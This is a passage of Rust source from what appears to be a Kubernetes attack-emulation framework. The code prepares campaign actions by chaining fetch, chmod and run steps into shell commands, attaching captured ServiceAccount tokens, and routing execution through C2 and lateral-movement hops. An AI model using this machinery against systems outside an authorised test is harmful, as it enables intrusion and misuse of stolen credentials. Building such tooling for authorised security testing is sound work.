    let steps_value = match procedure.steps.take() {
        Some(v) => v,
        None => return Ok(()),
    };

    let steps: Vec<StepSpec> = serde_json::from_value(steps_value).map_err(|e| {
        ExecuteActionError::InvalidInput(format!(
            "invalid steps in procedure '{}': {}",
            procedure.id, e
        ))
    })?;

    if steps.is_empty() {
        return Err(ExecuteActionError::InvalidInput(format!(
            "invalid steps in procedure '{}': empty steps list",
            procedure.id
        )));
    }

    let tool_id = procedure.tool.as_deref().unwrap_or("curl");

    let mut parts: Vec<String> = Vec::with_capacity(steps.len());
    for step in steps {
        match step {
            StepSpec::Fetch { fetch } => {
                let cmd = render_http_via_tool(&fetch, tool_id, armory).ok_or_else(|| {
                    ExecuteActionError::InvalidInput(format!(
                        "tool '{}' not found for fetch step in procedure '{}'",
                        tool_id, procedure.id
                    ))
                })?;
                parts.push(cmd);
            }
            StepSpec::Chmod { chmod } => {
                parts.push(format!("chmod {}", chmod.trim()));
            }
            StepSpec::Run { run } => {
                parts.push(run.trim().to_string());
            }
        }
    }

    procedure.command = parts.join(" && ");
    Ok(())
}

pub(super) fn materialize_k8s_request(
    procedure: &mut Procedure,
    armory: &Armory,
    auth_token: Option<&str>,
) -> Result<(), ExecuteActionError> {
    let k8s_req_val = match procedure.k8s_request.take() {
        Some(v) => v,
        None => return Ok(()),
    };

    let spec: KubernetesRequestSpec = serde_json::from_value(k8s_req_val).map_err(|e| {
        ExecuteActionError::InvalidInput(format!(
            "invalid k8s_request in procedure '{}': {}",
            procedure.id, e
        ))
    })?;
    validate_k8s_request_auth(&procedure.id, &spec)?;

    let url = build_k8s_url(&spec);

    let mut headers = HashMap::new();
    headers.insert("Accept".to_string(), "application/json".to_string());
    if let Some(token) = auth_token.map(str::trim).filter(|token| !token.is_empty()) {
        headers.insert("Authorization".to_string(), format!("Bearer {token}"));
    }

    let http_spec = HttpRequestSpec {
        authentication: String::new(),
        url,
        method: if spec.method.trim().is_empty() {
            "GET".to_string()
        } else {
            spec.method.trim().to_string()
        },
        headers,
        body: String::new(),
        timeout_seconds: spec.timeout_seconds,
        use_ca: spec.use_ca,
        ca_path: spec.ca_path,
        output: String::new(),
        follow_redirects: false,
        response_output_field: String::new(),
    };

    // `key: k8s-request` is a procedure selector used throughout the bundled
    // armory, not the ID of an HTTP rendering tool.
    let tool_id = procedure
        .tool
        .as_deref()
        .filter(|tool| *tool != "k8s-request")
        .unwrap_or("curl");

    procedure.command = render_http_via_tool(&http_spec, tool_id, armory).ok_or_else(|| {
        ExecuteActionError::InvalidInput(format!(
            "tool '{}' not found for k8s_request in procedure '{}'",
            tool_id, procedure.id
        ))
    })?;
    procedure.tool = Some(tool_id.to_string());

    Ok(())
}

fn materialize_abstract_http_request(
    procedure: &mut Procedure,
    armory: &Armory,
    auth_token: Option<&str>,
) -> Result<(), ExecuteActionError> {
    let http_req_val = match procedure.http_request.take() {
        Some(v) => v,
        None => return Ok(()),
    };

    let mut spec: HttpRequestSpec = serde_json::from_value(http_req_val).map_err(|e| {
        ExecuteActionError::InvalidInput(format!(
            "invalid http_request in procedure '{}': {}",
            procedure.id, e
        ))
    })?;

    if !spec.authentication.trim().is_empty() {
        let token = auth_token.map(str::trim).filter(|token| !token.is_empty()).ok_or_else(|| {
            ExecuteActionError::InvalidInput(format!(
                "authenticated http_request procedure '{}' requires a ServiceAccount Authenticate As identity",
                procedure.id
            ))
        })?;
        if spec
            .headers
            .keys()
            .any(|name| name.eq_ignore_ascii_case("authorization"))
        {
            return Err(ExecuteActionError::InvalidInput(format!(
                "authenticated http_request procedure '{}' must not declare its own Authorization header",
                procedure.id
            )));
        }
        spec.headers
            .insert("Authorization".to_string(), format!("Bearer {token}"));
    }

    let tool_id = procedure.tool.as_deref().unwrap_or("curl");

    procedure.command = render_http_via_tool(&spec, tool_id, armory).ok_or_else(|| {
        ExecuteActionError::InvalidInput(format!(
            "tool '{}' not found for http_request in procedure '{}'",
            tool_id, procedure.id
        ))
    })?;
    procedure.tool = Some(tool_id.to_string());

    Ok(())
}

/// Route a Lateral Movement action to the pre-resolved execution source.
///
/// Lateral Movement TTPs CREATE the exec edge to the victim rather than
/// requiring one to exist; they run FROM the compromised source.  The channel
/// was resolved (and `SRC` injected) in [`Campaign::resolve_lateral_src`]
/// before grounding so that effect strings like
/// `rce.can-exec(${SRC}, ${TARGET_ID})` are fully grounded.
///
/// Resolved execution routing: where a command runs, how its output must be
/// decoded, and - for multi-hop paths - the per-hop traversal breakdown.
struct ExecRoute {
    /// C2 backend id to dispatch through.
    backend_id: String,
    /// Semantic target entity id (attribution); always the request's target.
    target_id: String,
    /// Ordered physical execution hops from the C2 entry point to the target.
    exec_chain: Vec<String>,
    /// Output post-processing required before parsers run.
    output_transform: Option<OutputTransform>,
    /// Per-hop traversal breakdown for multi-hop routing, ordered from the C2
    /// entry point (outermost envelope) to the final target (innermost). Empty
    /// for direct/single-hop and local commands.
    traversal: Vec<TraversalHop>,
    /// Bare inner command on the final target, before any hop envelopes wrap
    /// it. Empty when there is no multi-hop traversal.
    inner_command: String,
    /// Authentication identity consumed by an outer transport layer. The
    /// action-selected identity remains on `ExecTtp.auth_identity_id`.
    transport_auth_identity_id: Option<String>,
}

/// Result of wrapping a command across intermediate hops.
struct HopWrap {
    /// Output post-processing required before parsers run.
    output_transform: Option<OutputTransform>,
    /// Per-hop traversal breakdown, outermost (C2) → innermost (target).
    traversal: Vec<TraversalHop>,
    /// Bare inner command on the final target, before any hop envelopes.
    inner_command: String,
    /// Authentication identity consumed while realizing the selected hops.
    transport_auth_identity_id: Option<String>,
}

impl ExecRoute {
    /// A direct/single-hop or local route with no per-hop traversal.
    fn direct(
        backend_id: String,
        target_id: String,
        exec_chain: Vec<String>,
        output_transform: Option<OutputTransform>,
    ) -> Self {
        Self {
            backend_id,
            target_id,
            exec_chain,
            output_transform,
            traversal: Vec::new(),
            inner_command: String::new(),
            transport_auth_identity_id: None,
        }
    }
}

fn route_lateral_movement(
    lateral_src: Option<ExecChannel>,
    target_id: &str,
) -> Result<ExecRoute, ExecuteActionError> {
    let ch = lateral_src.ok_or_else(|| {
        ExecuteActionError::InvariantViolation(
            "lateral movement exec source should have been resolved before routing".to_string(),
        )
    })?;
    let exec_entity = ch
        .exec_target_id
        .clone()
        .unwrap_or_else(|| target_id.to_string());

    tracing::info!(
        target_id = %target_id,
        selected_source = %exec_entity,
        backend_id = %ch.backend_id,
        chain = %format_exec_chain(ch.backend_id.as_str(), &ch.hops, exec_entity.as_str()),
        "selected lateral-movement execution chain"
    );
    Ok(ExecRoute::direct(
        ch.backend_id,
        target_id.to_string(),
        vec![exec_entity.clone()],
        None,
    ))
}

fn current_time_millis() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0)
}

// ---------------------------------------------------------------------------
// Campaign impl - action preparation pipeline
// ---------------------------------------------------------------------------

impl Campaign {
    /// Select an observed executor-local API trust file only for that Pod's
    /// in-cluster API origin. Never infer kubelet trust from an API-server CA,
    /// borrow a path from the semantic target, or override explicit CA input.
    fn bind_request_trust(
        &self,
        procedure: &mut Procedure,
        args: &HashMap<String, String>,
        executor: Option<&str>,
        native: bool,
    ) {
        if native {
            return;
        }
        let Some(executor) = executor.and_then(|id| self.entities.find::<Pod>(&EntityId::new(id)))
        else {
            return;
        };
        const CA: &str = "/var/run/secrets/kubernetes.io/serviceaccount/ca.crt";
        if !executor.system.files.iter().any(|path| path == CA) {
            return;
        }
        let Some(request) = procedure
            .k8s_request
            .as_mut()
            .or(procedure.http_request.as_mut())
        else {
            return;
        };
        let mut grounded = request.clone();
        ground_json_value(&mut grounded, args);
        let endpoint = grounded
            .get("api_server")
            .or_else(|| grounded.get("url"))
            .and_then(JsonValue::as_str)
            .and_then(|url| url::Url::parse(url).ok());
        let Some(endpoint) = endpoint else {
            return;
        };
        let cluster_api = url::Url::parse(crate::grounding::DEFAULT_API_SERVER)
            .expect("valid default API origin");
        if endpoint.origin() != cluster_api.origin() {
            return;
        }
        let Ok(verify) = grounded
            .get("use_ca")
            .cloned()
            .map(serde_json::from_value::<BoolOrString>)
            .transpose()
        else {
            return;
        };
        if !verify.unwrap_or_default().is_true()
            || grounded
                .get("ca_path")
                .and_then(JsonValue::as_str)
                .is_some_and(|path| !path.is_empty())
        {
            return;
        }
        request["ca_path"] = JsonValue::String(CA.into());
    }

    /// Prepare a TTP action for execution via a clean six-stage pipeline.
    ///
    /// ```text
    /// validate_request        - reject empty IDs immediately
    ///   → assert_target_exists  - target must be in the campaign
    ///   → resolve_ttp_and_defaults - TTP lookup + param default filling
    ///   → [delegate to prepare_action_with_ttp for stages 2-6]
    /// ```
    ///
    /// Each stage takes typed inputs and returns typed outputs; errors short-
    /// circuit via `?`.  `${SRC}` is injected exactly once (in
    /// `resolve_lateral_src`) so there is no risk of the two old injection sites
    /// conflicting.
    pub fn prepare_action(
        &mut self,
        request: ExecuteActionRequest,
        armory: &Armory,
    ) -> Result<ExecTtp, ExecuteActionError> {
        // Stage 1: validate inputs and look up static data.
        validate_request(&request)?;
        self.assert_target_exists(&request.target_id)?;
        let reasoning = request.reasoning.unwrap_or_default();
        let execution_timeout_seconds = request
            .execution_timeout_seconds
            .unwrap_or(c2::DEFAULT_EXECUTION_TIMEOUT_SECONDS);
        let (ttp, args) = resolve_ttp_and_defaults(&request.action_id, request.args, armory)?;
        let mut exec = self.prepare_action_with_ttp(
            request.target_id,
            request.exec_system_id,
            request.auth_identity_id,
            request.procedure_id,
            ttp,
            args,
            armory,
        )?;
        exec.participant = request.participant;
        exec.reasoning = reasoning;
        exec.execution_timeout_seconds = execution_timeout_seconds;
        Ok(exec)
    }

    /// Persist a failed execution attempt that never reached dispatch.
    ///
    /// Preparation can fail before an [`ExecTtp`] exists, so this records the
    /// original request and returns a TTP description suitable for the
    /// terminal campaign event published by the caller.
    pub fn record_preparation_failure(
        &mut self,
        request: &ExecuteActionRequest,
        armory: &Armory,
        error: &ExecuteActionError,
    ) -> (ExecutionRecord, Ttp) {
        let cmd_id = generate_cmd_id();
        let ttp = armory
            .get_ttp(&request.action_id)
            .cloned()
            .unwrap_or_else(|| Ttp::new(&request.action_id, &request.action_id, ""));
        let reason = match error {
            ExecuteActionError::InvalidInput(reason)
            | ExecuteActionError::NotFound(reason)
            | ExecuteActionError::NoExecChannel(reason)
            | ExecuteActionError::InvariantViolation(reason) => reason.clone(),
        };
        let mut normalized_request = request.clone();
        let parameter_identity = normalized_request
            .args
            .remove("K8S_AUTH")
            .filter(|identity| !identity.trim().is_empty());
        if normalized_request.auth_identity_id.is_none() {
            normalized_request.auth_identity_id = parameter_identity;
        }
        redact_url_credentials(&mut normalized_request.args);
        let record = ExecutionRecord::from_preparation_failure(
            cmd_id,
            &normalized_request,
            ttp.name.clone(),
            ttp.tactic.clone(),
            reason,
        );

        self.append_execution_record(record.clone());
        (record, ttp)
    }

    /// Internal pipeline: stages 2-6 of action preparation.
    ///
    /// Called by both `prepare_action` (normal attack steps) and
    /// `build_cleanup_actions` (synthesized cleanup TTPs).  Does NOT validate
    /// that the target entity is in the campaign - the caller is responsible
    /// for deciding whether to skip missing targets.
    #[allow(clippy::too_many_arguments)]
    pub(super) fn prepare_action_with_ttp(
        &mut self,
        target_id: String,
        exec_system_id: Option<String>,
        requested_auth_identity_id: Option<String>,
        procedure_id: Option<String>,
        mut ttp: Ttp,
        mut args: HashMap<String, String>,
        armory: &Armory,
    ) -> Result<ExecTtp, ExecuteActionError> {
        if !crate::ttp_applicability::ttp_session_upgrade_satisfied(&ttp, self, &target_id) {
            return Err(ExecuteActionError::InvalidInput(format!(
                "action '{}' cannot start another Ranplant session because target '{}' already has an active Ranplant session",
                ttp.id, target_id
            )));
        }

        let (resolution, procedure_plans) = crate::action_resolution::resolve_action_planned(
            &ttp,
            self,
            &target_id,
            &crate::action_resolution::ActionResolutionInput {
                args: args.clone(),
                auth_identity_id: requested_auth_identity_id.clone(),
                procedure_id: procedure_id.clone(),
                exec_system_id: exec_system_id.clone(),
            },
            &ClientExecutionPlanner::new(self),
        )
        .ok_or_else(|| {
            ExecuteActionError::NotFound(format!("failed to get target entity: {target_id}"))
        })?;
        for argument in resolution.arguments {
            match argument.status {
                crate::action_resolution::ArgumentResolutionStatus::Omitted => {
                    // Omitted optional inputs have an empty value at the
                    // rendering boundary, not an unresolved ${NAME} path.
                    args.insert(argument.name, String::new());
                }
                crate::action_resolution::ArgumentResolutionStatus::Resolved
                | crate::action_resolution::ArgumentResolutionStatus::Defaulted => {
                    if let Some(value) = argument.value {
                        let replace = args.get(&argument.name).is_none_or(|current| {
                            current.trim().is_empty() || current.trim().starts_with("${")
                        });
                        if replace {
                            args.insert(argument.name, value);
                        }
                    }
                }
                crate::action_resolution::ArgumentResolutionStatus::Blocked
                | crate::action_resolution::ArgumentResolutionStatus::NeedsChoice
                | crate::action_resolution::ArgumentResolutionStatus::NeedsInput
                    if argument.required =>
                {
                    return Err(ExecuteActionError::InvalidInput(
                        argument.reason.unwrap_or_else(|| {
                            format!("parameter '{}' is not resolved", argument.name)
                        }),
                    ));
                }
                _ => {}
            }
        }

        // Fill param defaults that weren't already in args.
        for p in &ttp.params {
            if !args.contains_key(&p.name) && !p.default.is_empty() {
                args.insert(p.name.clone(), p.default.clone());
            }
        }
        ground_listener_defaults(&ttp, &mut args, self)?;
        resolve_argument_dependencies(&mut args);
        normalize_string_list_params(&ttp, &mut args)?;
        validate_option_params(&ttp, &args)?;
        validate_typed_path_params(&ttp, &args)?;

        // This action's semantic target is the selected Pod. Never allow
        // legacy Namespace/PodName arguments to redirect execution elsewhere.
        if ttp.id == armory::VALID_ACCOUNTS_KUBECONFIG_ID {
            let Some((namespace, pod_name)) = split_pod_entity_id(&target_id) else {
                return Err(ExecuteActionError::InvalidInput(format!(
                    "action '{}' requires a Pod target in the form ns/<namespace>/pod/<name>",
                    ttp.id
                )));
            };
            for key in ["NAMESPACE", "NS"] {
                args.insert(key.to_string(), namespace.to_string());
            }
            for key in ["PODNAME", "POD_NAME"] {
                args.insert(key.to_string(), pod_name.to_string());
            }
            // Runtime context is authoritative and must replace stale values
            // embedded by plans exported before context args were filtered.
            args.insert("TARGET_ID".to_string(), target_id.clone());
            args.insert("SRC".to_string(), target_id.clone());
            args.remove("PROCEDURE_CMD");

            // The Kubernetes exec API requires an explicit container when a
            // Pod has more than one. Match kubectl's documented default by
            // selecting the first discovered container when the caller did
            // not make a selection. Keep an explicit value unchanged, and
            // retain the API default when container discovery has no data.
            if args
                .get("Container")
                .is_none_or(|container| container.trim().is_empty())
            {
                if let Some(container) = self
                    .entities
                    .find::<Pod>(&EntityId::new(&target_id))
                    .and_then(|pod| pod.containers.first())
                    .map(|container| container.name.clone())
                {
                    args.insert("Container".to_string(), container);
                }
            }
        }

        let (procedure_index, mut procedure) = self.select_procedure(
            &ttp,
            procedure_id.as_deref(),
            &target_id,
            exec_system_id.as_deref(),
            &procedure_plans,
        )?;
        let execution_semantics = ProcedureExecutionSemantics::from_definition(&procedure);
        let resolved_auth = if execution_semantics.uses_k8s_auth {
            let uses_default_kubeconfig = procedure.is_local_command == Some(true)
                && procedure.command.contains("kubectl ")
                && !procedure.command.contains("${K8S_AUTH}");
            let is_kubernetes_exec_session = matches!(
                procedure.operation,
                ProcedureOperation::KubernetesExecSession { .. }
            );
            if procedure.command.contains("kubectl ")
                && !procedure.command.contains("${K8S_AUTH}")
                && !uses_default_kubeconfig
                && !is_kubernetes_exec_session
            {
                return Err(ExecuteActionError::InvalidInput(format!(
                    "Kubernetes procedure '{}' must use ${{K8S_AUTH}} instead of TOKEN or ambient authentication",
                    procedure.id
                )));
            }

            let parameter_identity = args
                .remove("K8S_AUTH")
                .map(|identity| identity.trim().to_string())
                .filter(|identity| !identity.is_empty());
            let canonical_identity = requested_auth_identity_id
                .as_deref()
                .map(str::trim)
                .filter(|identity| !identity.is_empty())
                .map(str::to_string);
            let requested_identity = match (canonical_identity, parameter_identity) {
                (Some(canonical), Some(parameter)) if canonical != parameter => {
                    return Err(ExecuteActionError::InvalidInput(
                        "authIdentityId and args.K8S_AUTH select different identities".to_string(),
                    ));
                }
                (Some(canonical), _) => Some(canonical),
                (None, parameter) => parameter,
            };
            let legacy_token = args.remove("TOKEN").unwrap_or_default();
            if requested_identity.is_some() && !legacy_token.trim().is_empty() {
                return Err(ExecuteActionError::InvalidInput(
                    "Kubernetes authentication selectors and legacy args.TOKEN cannot be supplied together"
                        .to_string(),
                ));
            }

            let eligible_identities =
                crate::ttp_applicability::eligible_auth_identities(&ttp, self, &target_id);
            let legacy_identity = if legacy_token.trim().is_empty() {
                None
            } else if eligible_identities
                .iter()
                .any(|identity| identity.id == legacy_token.trim())
                && self
                    .entities
                    .find::<ServiceAccount>(&EntityId::new(legacy_token.trim()))
                    .is_some()
            {
                tracing::warn!(
                    action_id = %ttp.id,
                    "legacy args.TOKEN authentication selector is deprecated; use authIdentityId"
                );
                Some(legacy_token.trim().to_string())
            } else {
                return Err(ExecuteActionError::InvalidInput(
                    "legacy args.TOKEN must contain an eligible ServiceAccount entity ID; raw Kubernetes tokens are no longer accepted"
                        .to_string(),
                ));
            };
            let implicit_identity = eligible_identities
                .iter()
                .find(|identity| identity.id == target_id)
                .map(|identity| identity.id.clone())
                .or_else(|| {
                    (eligible_identities.len() == 1).then(|| eligible_identities[0].id.clone())
                });
            let identity_id = requested_identity.or(legacy_identity).or({
                if uses_default_kubeconfig {
                    None
                } else {
                    implicit_identity
                }
            });
            match identity_id {
                None if uses_default_kubeconfig => {
                    // An explicitly local procedure is executed on the Ran
                    // host, where kubectl can resolve its normal configuration.
                    // It has no Authenticate As binding to persist or display.
                    None
                }
                None => {
                    return Err(ExecuteActionError::InvalidInput(format!(
                        "action '{}' requires an Authenticate As identity",
                        ttp.id
                    )));
                }
                Some(identity_id) => {
                    if !eligible_identities
                        .iter()
                        .any(|identity| identity.id == identity_id)
                    {
                        return Err(ExecuteActionError::InvalidInput(format!(
                            "authentication identity '{}' is not eligible for action '{}'",
                            identity_id, ttp.id
                        )));
                    }

                    let entity_id = EntityId::new(&identity_id);
                    if let Some(account) = self.entities.find::<ServiceAccount>(&entity_id) {
                        let token = account.raw_token().ok_or_else(|| {
                            ExecuteActionError::InvalidInput(format!(
                                "ServiceAccount '{}' has no captured token",
                                identity_id
                            ))
                        })?;
                        Some(ResolvedK8sAuth::ServiceAccount {
                            id: identity_id,
                            token: token.to_string(),
                        })
                    } else if let Some(credential) = self.entities.find::<K8sCredential>(&entity_id)
                    {
                        let local_usable = credential.active
                            || self.is_operator_host_credential(&entity_id)
                            || crate::ttp_applicability::credential_has_replayable_auth(credential);
                        if !local_usable {
                            return Err(ExecuteActionError::InvalidInput(format!(
                                "K8sCredential '{}' has no replayable authentication material",
                                identity_id
                            )));
                        }
                        Some(ResolvedK8sAuth::Kubeconfig {
                            id: identity_id,
                            context: credential.context_name.clone(),
                        })
                    } else {
                        return Err(ExecuteActionError::InvalidInput(format!(
                            "authentication identity '{}' is neither a captured ServiceAccount nor a usable local K8sCredential",
                            identity_id
                        )));
                    }
                }
            }
        } else {
            None
        };
        let auth_identity_id = if execution_semantics.uses_k8s_auth {
            resolved_auth
                .as_ref()
                .map(|auth| auth.id().to_string())
                .or_else(|| {
                    requested_auth_identity_id.filter(|identity| !identity.trim().is_empty())
                })
        } else {
            None
        };
        let use_kubeconfig = resolved_auth
            .as_ref()
            .is_some_and(|auth| auth.uses_kubeconfig() || procedure.is_local_command == Some(true));

        // Plan clients from the original definition. Lowering only produces a
        // payload and must never decide where that payload executes.
        let client_plan = if execution_semantics.needs_client_plan() {
            let plan = procedure_plans[procedure_index]
                .clone()
                .expect("client definition was planned")?;
            if plan.auth_identity_id != auth_identity_id {
                return Err(ExecuteActionError::InvariantViolation(
                    "authentication binding changed after execution planning".into(),
                ));
            }
            Some(plan)
        } else {
            None
        };
        let exec_hint = normalise_exec_hint(exec_system_id.as_deref(), &target_id);

        // Stage 3: inject context args (NS / NODE / TOKEN) from the target entity
        // before template substitution so cross-param references like `${NS}` in
        // arg defaults resolve correctly.
        ground_args_from_context(&mut args, &target_id, self);
        ground_entity_parameters(&ttp, &mut args, &target_id, self)
            .map_err(ExecuteActionError::InvalidInput)?;
        resolve_argument_dependencies(&mut args);
        validate_grounded_entity_params(&ttp, &args)?;
        if self
            .entities
            .contains::<K8sCluster>(&EntityId::new(&target_id))
        {
            let selected_namespace = resolved_auth.as_ref().and_then(|auth| match auth {
                ResolvedK8sAuth::Kubeconfig { id, .. } => self
                    .entities
                    .find::<K8sCredential>(&EntityId::new(id))
                    .and_then(|credential| credential.default_namespace.clone()),
                ResolvedK8sAuth::ServiceAccount { id, .. } => self
                    .entities
                    .find::<ServiceAccount>(&EntityId::new(id))
                    .and_then(|account| account.meta.namespace.clone()),
            });
            if let Some(selected_namespace) = selected_namespace {
                for param in &ttp.params {
                    let is_namespace_param = param.param_type.eq_ignore_ascii_case("Namespace")
                        || param.name.eq_ignore_ascii_case("Namespace")
                        || param.name.eq_ignore_ascii_case("NS");
                    if is_namespace_param
                        && args
                            .get(&param.name)
                            .is_none_or(|value| value.trim().is_empty())
                    {
                        args.insert(param.name.clone(), selected_namespace.clone());
                    }
                }
            }
        }
        if resolved_auth.is_some() {
            args.remove("TOKEN");
        }
        // Stage 4: resolve lateral-movement source and inject SRC - single,
        // authoritative site.  For non-lateral TTPs this is a no-op.
        let lateral_src = if client_plan.is_some() {
            None
        } else {
            self.resolve_lateral_src(&ttp.tactic, exec_hint.as_deref(), &mut args)?
        };

        if let Some(executor_id) = client_plan
            .as_ref()
            .and_then(ClientExecutionPlan::executor_id)
        {
            args.insert("SRC".to_string(), executor_id.to_string());
            args.insert("src".to_string(), executor_id.to_string());
        }

        // Host commands use their target as SRC. Client procedures use the
        // planned execution environment, independently of resource addressing.
        if client_plan.is_none() && !args.contains_key("SRC") {
            args.insert("SRC".to_string(), target_id.clone());
        }

        // Stage 4.5: expand ${REF.PROP} placeholders in arg values now that SRC
        // and TARGET_ID are both present (e.g. ${SRC.MOUNT_PATH} → first host path,
        // ${TARGET.IP} → target entity's IP address).
        // TARGET_ID must be injected before ground_entity_ref_vars so that
        // ${TARGET.*} references in parameter defaults (e.g. CIDR = "${TARGET.IP}/24")
        // are resolved correctly.
        args.entry("TARGET_ID".to_string())
            .or_insert_with(|| target_id.clone());
        ground_entity_ref_vars(&mut args, self);
        resolve_argument_dependencies(&mut args);

        // Stage 5: ground the procedure command and effects. K8S_AUTH is an
        // ephemeral built-in and is removed from persisted execution args.
        if let Some(auth) = &resolved_auth {
            args.insert(
                "K8S_AUTH".to_string(),
                auth.kubectl_arg(procedure.is_local_command == Some(true)),
            );
        }
        self.bind_request_trust(
            &mut procedure,
            &args,
            client_plan
                .as_ref()
                .and_then(ClientExecutionPlan::executor_id),
            use_kubeconfig,
        );
        let procedure_envelope = materialize_procedure_envelope(
            &procedure,
            &args,
            armory,
            resolved_auth.as_ref().and_then(ResolvedK8sAuth::token),
            use_kubeconfig,
        )?;
        args.entry("PROCEDURE_CMD".to_string())
            .or_insert(procedure_envelope);
        ground_procedure_and_effects(&mut procedure, &mut ttp.effects, &mut args, &ttp.id);
        args.remove("K8S_AUTH");
        let procedure_output_transform = http_response_output_transform(&procedure);
        if let Some(OutputTransform::JsonField { field }) = &procedure_output_transform {
            args.insert(
                "__RAN_PROCEDURE_RESPONSE_OUTPUT_FIELD".to_string(),
                field.clone(),
            );
        }
        if is_local_control_operation(&procedure.operation)
            && matches!(resolved_auth, Some(ResolvedK8sAuth::ServiceAccount { .. }))
        {
            return Err(ExecuteActionError::InvalidInput(format!(
                "procedure '{}' uses the active Kubernetes client and cannot realize a ServiceAccount Authenticate As identity",
                procedure.id
            )));
        }
        if use_kubeconfig {
            if procedure.command.trim().is_empty() {
                if let Some(request) = procedure.k8s_request.clone() {
                    procedure.command = describe_k8s_request(&procedure.id, request)?;
                } else if let Some(request) = procedure.http_request.clone() {
                    procedure.command =
                        describe_authenticated_http_request(&procedure.id, request)?;
                }
            }
            if !execution_semantics.uses_k8s_auth {
                return Err(ExecuteActionError::InvalidInput(format!(
                    "procedure '{}' does not support kubeconfig authentication",
                    procedure.id
                )));
            }
        } else {
            materialize_k8s_request(
                &mut procedure,
                armory,
                resolved_auth.as_ref().and_then(ResolvedK8sAuth::token),
            )?;
        }
        materialize_steps(&mut procedure, armory)?;
        if !use_kubeconfig {
            materialize_abstract_http_request(
                &mut procedure,
                armory,
                resolved_auth.as_ref().and_then(ResolvedK8sAuth::token),
            )?;
        }

        // Stage 6: resolve C2 channel (may wrap procedure.command for multi-hop).
        let executed_tool = procedure_required_tool(&procedure);
        let planned_executor = client_plan
            .as_ref()
            .map(|plan| plan.executor_id().map(str::to_string));
        let mut route = self.route_exec_channel(
            &target_id,
            &ttp.tactic,
            &mut procedure,
            &args,
            execution_semantics,
            use_kubeconfig,
            client_plan,
            exec_hint.as_deref(),
            lateral_src,
        )?;
        if route.output_transform.is_some() && procedure_output_transform.is_some() {
            return Err(ExecuteActionError::InvariantViolation(
                "execution route and procedure both require output transforms; transform composition is not supported"
                    .to_string(),
            ));
        }
        if procedure_output_transform.is_some() {
            route.output_transform = procedure_output_transform;
        }
        let operation = materialize_execution_operation(&procedure, use_kubeconfig)?;
        let execution_environment = Some(ran_domain::ExecutionEnvironment {
            system_id: planned_executor.unwrap_or_else(|| {
                if route.exec_chain.is_empty() {
                    self.graph
                        .sources_of(&EntityId::new(BUILTIN_C2_ID), "contains")
                        .into_iter()
                        .find(|id| self.entities.contains::<ran_domain::OperatorHost>(id))
                        .map(|id| id.0.clone())
                } else {
                    route.exec_chain.last().cloned()
                }
            }),
            tool: if matches!(
                operation,
                ExecutionOperation::KubernetesRequest { .. }
                    | ExecutionOperation::AuthenticatedHttpRequest { .. }
            ) {
                None
            } else {
                executed_tool
            },
            auth_identity_id: execution_semantics
                .uses_k8s_auth
                .then(|| auth_identity_id.clone())
                .flatten(),
        });
        let transport_environment =
            (route.exec_chain.len() > 1).then(|| ran_domain::ExecutionEnvironment {
                system_id: route.exec_chain.first().cloned(),
                // This is a runtime-generated transport wrapper, not the user
                // procedure. Apply the same shell-aware inference as procedure
                // evidence so assignments, builtins, and dynamic words never
                // become executable provenance.
                tool: leading_shell_executable(&procedure.command)
                    .as_deref()
                    .and_then(binary_map_key)
                    .map(str::to_string),
                auth_identity_id: route.transport_auth_identity_id.clone(),
            });

        let cmd_id = generate_cmd_id();

        // Record the traversal breakdown as side data keyed by command id - kept
        // off `ExecTtp`/`ExecutionRecord` so it never touches the execution or
        // scoring data model. Surfaced by the flow API by joining on id.
        if let Some(traversal) = self.build_command_traversal(&route, &procedure.command) {
            tracing::info!(
                cmd_id = %cmd_id,
                target_id = %route.target_id,
                backend_id = %route.backend_id,
                route_warning_count = traversal.warnings.len(),
                "resolved execution route"
            );
            self.command_traversals.insert(cmd_id.clone(), traversal);
        }

        Ok(ExecTtp {
            participant: None,
            execution_environment,
            transport_environment,
            id: cmd_id,
            ttp,
            procedure,
            operation,
            args,
            target_id: route.target_id,
            exec_chain: route.exec_chain,
            exec_system_id: route.backend_id,
            auth_identity_id,
            started_at_ms: current_time_millis(),
            execution_timeout_seconds: c2::DEFAULT_EXECUTION_TIMEOUT_SECONDS,
            output_transform: route.output_transform,
            is_cleanup: false,
            reasoning: String::new(),
        })
    }

    pub fn build_cleanup_actions(&mut self, armory: &Armory) -> Vec<ExecTtp> {
        self.build_cleanup_actions_with_failures(armory).0
    }

    pub fn build_cleanup_actions_with_failures(
        &mut self,
        armory: &Armory,
    ) -> (Vec<ExecTtp>, Vec<String>) {
        let records: Vec<crate::execution_record::ExecutionRecord> = self.execution_records.clone();

        let mut actions = Vec::new();
        let mut failures = Vec::new();

        for record in records.iter().rev() {
            if record.is_cleanup || self.cleanup_satisfied.contains(&record.id) {
                continue;
            }

            let Some(ttp) = armory.get_ttp(&record.ttp_id) else {
                continue;
            };

            let Some(ref cleanup_proc) = ttp.cleanup else {
                continue;
            };

            let cleanup_ttp = Ttp {
                description: ttp.description.clone(),
                techniques: ttp.techniques.clone(),
                status: ttp.status.clone(),
                params: ttp.params.clone(),
                requires: ttp.requires.clone(),
                procedures: vec![cleanup_proc.clone()],
                ..Ttp::new(
                    format!("{}_cleanup", ttp.id),
                    format!("{} Cleanup", ttp.name),
                    ttp.tactic.clone(),
                )
            };

            match self.prepare_action_with_ttp(
                record.target_id.clone(),
                None,
                record.auth_identity_id.clone(),
                Some(cleanup_proc.id.clone()),
                cleanup_ttp,
                record.args.clone(),
                armory,
            ) {
                Ok(mut exec) => {
                    exec.is_cleanup = true;
                    exec.participant = record.participant.clone();
                    self.cleanup_sources
                        .insert(exec.id.clone(), record.id.clone());
                    actions.push(exec);
                }
                Err(e) => {
                    failures.push(format!(
                        "{} cleanup preparation failed: {e:?}",
                        record.ttp_id
                    ));
                    tracing::warn!(
                        ttp_id = %record.ttp_id,
                        target_id = %record.target_id,
                        error = ?e,
                        "failed to build cleanup action; skipping"
                    );
                }
            }
        }

        (actions, failures)
    }

    fn assert_target_exists(&self, target_id: &str) -> Result<(), ExecuteActionError> {
        let exists = self
            .get_entities()
            .into_iter()
            .any(|entity| entity.entity_id().0 == target_id);
        if !exists {
            return Err(ExecuteActionError::NotFound(format!(
                "failed to get target entity: {}",
                target_id
            )));
        }
        Ok(())
    }

    /// Resolve the lateral-movement execution source and inject `SRC`/`src`
    /// into `args`.
    ///
    /// This is the **single** place where `${SRC}` is injected for Lateral
    /// Movement TTPs.  The old code had two separate injection sites - one for a
    /// caller-supplied entity hint and one for the graph-resolved source - that
